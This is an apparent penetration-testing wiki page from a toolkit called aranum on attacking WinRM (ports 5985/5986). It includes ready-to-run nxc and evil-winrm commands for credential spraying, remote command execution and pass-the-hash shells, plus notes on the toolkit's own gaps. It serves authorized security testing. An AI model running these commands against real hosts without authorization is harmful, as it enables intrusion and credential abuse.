---
service: winrm
title: WinRM (Windows Remote Management)
ports: 5985, 5986
aliases: wsman, winrm-http, winrm-https
---

# WinRM — quick wins

**When you see it:** 5985/tcp open (HTTP) or 5986/tcp (HTTPS) and `nxc winrm H -u U -p P`
returns `[+] ... (Pwn3d!)` → the user has `Remote Management Users` or local admin rights
and an interactive PowerShell session is one command away.

> Authorized testing only. This is a thin attack surface — without credentials or a hash,
> WinRM yields nothing. Steps marked ✏️ execute commands on the target.

> **Dispatcher does not prove success.** `enum-winrm.sh` runs `nxc winrm` with `|| true`
> and writes an unconditional "dispatcher done" line at the end, so completion is **not**
> evidence that any host authenticated. Likewise, the `Hint: evil-winrm -i <ip>…` line in
> `_hints.txt` is appended for **every** target the moment `evil-winrm` is on PATH and
> `ENUM_USER` is set — it is not filtered by `nxc`'s results. Treat `_hints.txt` as a
> reminder, not a success signal; drive follow-up strictly from `$OUT/nxc_winrm.txt`.

### After aranum runs — read the artefacts first
Decision gate before launching evil-winrm:
1. Open `$OUT/nxc_winrm.txt`. Pick only hosts marked `[+]` with a `(Pwn3d!)` or valid
   auth line — that is the dispatcher's one source of truth for "authenticated".
2. If `$OUT/nxc_winrm_whoami.txt` exists (dispatcher wrote it only when `ENUM_USER` was
   set), read the `whoami /priv` and `whoami /groups` output to decide whether you need
   local escalation first or can drop straight into a shell.
3. Match your auth material to the right command below — password → `-p`, hash → `-H`.
   The dispatcher's generic `_hints.txt` line is `-p`-only and will not work for the
   hash-only path.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-winrm.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-winrm.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5985, 5986`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nxc`

### Phase catalog

- **1 / discovery** — WinRM protocol discovery
- **2 / enumeration** — Auth/anonymous behavior checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-RAN-NO-CONNECT.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nxc winrm H -u '' -p ''           # check if port responds; no anon auth
curl -s http://H:5985/wsman        # HTTP 401 = WinRM present; no body = filtered
nmap -Pn -p5985,5986 H             # confirm ports open
```

## Quick wins

### Credential validation
```sh
nxc winrm H -u U -p P
nxc winrm H -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
```
*Why:* nxc tests whether the account belongs to `Remote Management Users` or has local
admin. A `(Pwn3d!)` marker means `evil-winrm` will open an interactive shell. No creds =
nothing useful here — pivot to SMB/Kerberos attacks first.

### Privilege snapshot ✏️
```sh
nxc winrm H -u U -p P -x 'whoami /priv && whoami /groups && hostname'
```
*Why:* Quick one-liner to confirm privilege level and group membership before opening a
full shell — useful for deciding whether to proceed or escalate first.

### Interactive shell with password ✏️
```sh
evil-winrm -i H -u U -p P
```
*Why:* Drops into a PowerShell session with history, tab-complete, and upload/download
built in (`upload`, `download` commands). Full PowerShell access on the target.

### Pass-the-hash shell (no cleartext needed) ✏️
```sh
evil-winrm -i H -u U -H NTLMHASH
# Or via nxc:
nxc winrm H -u U -H NTLMHASH
```
*Why:* WinRM uses NTLM authentication — the NT hash alone is sufficient. Pair with hashes
captured from SAM dump, secretsdump, or Mimikatz. Only the NT portion of the full hash is
needed.

> **Note:** the dispatcher's `_hints.txt` line is built as
> `evil-winrm -i <ip> -u $ENUM_USER -p $ENUM_PASS` — it is **not** the right command for
> the hash-only path. Rebuild the line with `-H NTLMHASH` yourself, and if `ENUM_PASS` is
> set during a hash-based run, be aware the dispatcher wrote a cleartext placeholder into
> the evidence directory (`$OUT/_hints.txt`); scrub or ignore that file before handing
> the artefact tree to anyone else.

### HTTPS / certificate-based (5986) — manual, dispatcher does NOT cover ✏️
```sh
evil-winrm -i H -u U -p P -S              # ignore self-signed cert
evil-winrm -i H -u U -c cert.pem -k key.pem -S   # client cert auth
```
*Why:* 5986 uses TLS — useful when the HTTP endpoint is firewalled. Client certificate
auth is rare but sometimes configured on hardened management hosts.

> **Dispatcher gap.** `enum-winrm.sh` reduces its input to bare IPs
> (`IPS=$(ips_only "$TARGETS")`) and invokes `nxc winrm` with no port and no `--ssl`,
> so it tests whatever default WinRM port NetExec picks (5985). There is **no**
> override to target 5986 from the dispatcher itself. If HTTPS WinRM is the only path
> on your target, run `nxc winrm H --ssl` (or `-p 5986 --ssl`) manually and feed
> any successful hits straight into the evil-winrm commands above.

## aranum helpers
- `aranumtoolkit/network/enum-winrm.sh` — dispatcher. Uses nxc/NetExec's
  file-of-targets interface (requires **nxc 1.5.1+** — earlier builds accept `-` for
  stdin, which nxc 1.5.1+ reads as "no target"; the dispatcher stages the IP list to a
  temp file instead). Writes:
  - `$OUT/nxc_winrm.txt` — the credential-validation pass output (always written).
  - `$OUT/nxc_winrm_whoami.txt` — `whoami /priv && whoami /groups && hostname`
    output. **Only written when `ENUM_USER` is set.** Absent means the dispatcher
    didn't try, not that the host refused.
  - `$OUT/_hints.txt` — a single generic `evil-winrm -i <ip> -u $ENUM_USER
    -p $ENUM_PASS` line, appended whenever `evil-winrm` is on PATH and `ENUM_USER` is
    set. **Not filtered by nxc's results** and **always `-p`-based** — see the caveat
    under the hash-only workflow.
- `aranumtoolkit/network/bulk-enum-windows.py` — mass WinRM check across a target list,
  correlating results from SMB/Kerberos/RDP dispatchers into a single findings file.
- `standalones/creds/hash-format.py` — format captured hashes for PTH input.

The WinRM dispatcher's credentialed enumeration routes through nxc/netexec — when that tool is not installed the dispatcher emits a dependency-skipping line and no AD-user / share / interactive-shell evidence is written.


## Gotchas
- WinRM is only enabled by default on Windows Server; workstations require `Enable-PSRemoting`
  or GPO push. An open 5985 on a workstation is a deliberate config — high value target.
- `Remote Management Users` group membership is sufficient for a shell but not for admin
  actions — check token privileges. `SeDebugPrivilege` or `SeImpersonatePrivilege` in
  `whoami /priv` output = local escalation likely available.
- 5986 with a self-signed cert will fail without `-S` (`--ssl`) or cert trust — always
  pass `-S` when targeting 5986.
- PTH via evil-winrm requires the full NT hash (32 hex chars); NTLM (LM:NT colon-form)
  is also accepted — `hash-format.py` handles the conversion.
- WinRM traffic is logged to `Microsoft-Windows-WinRM/Operational` on the target —
  assume your session is visible in a monitored environment.
- `nxc` 1.5.1+ no longer accepts `-` as the stdin-target sentinel: it reads a
  file-of-targets as a positional argument and treats a literal `-` as "no target
  given", so the dispatcher stages `$IPS` into a mktemp'd targets file and passes
  the path. Operators invoking `nxc winrm` by hand must do the same; piping the
  target list into `-` is a silent no-op under 1.5.1 and later.

## Sources
- HackTricks `winrm`; Hackviser WinRM pentesting;
  evil-winrm README (Hackplayers/evil-winrm); NetExec wiki WinRM.

<!-- rev10:capabilities:start -->
<!-- synced from enum-winrm.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** HONEST-SKIP — no free rootless real implementation of this protocol exists on Docker Hub or in Debian stable, so the v8 sweep does not run `enum-winrm.sh` against a live daemon.

**Why skipped:** The `winrm` dispatcher targets the Microsoft Windows Remote Management (WinRM / WSMan) service on 5985/5986. WinRM is implemented in Windows http.sys + Microsoft-HTTPAPI/2.0 and has no free Linux or rootless Docker implementation (OMI is Linux-only for client use and is EOL; it was never a full server). Requires a real Windows host.

A HONEST-SKIP row is explicitly **not** a live validation. The dispatcher continues to be covered by unit tests under `aranumtoolkit/tests/` that parse captured real-response fixtures extracted from real engagement evidence. To promote this dispatcher to REAL-DAEMON, we would need a free rootless upstream implementation of the protocol; see the OPSEC §9 and Docker-image hunt log in the v0.36.27 release notes for the alternatives that were evaluated and rejected.

<!-- v8_validation:end -->

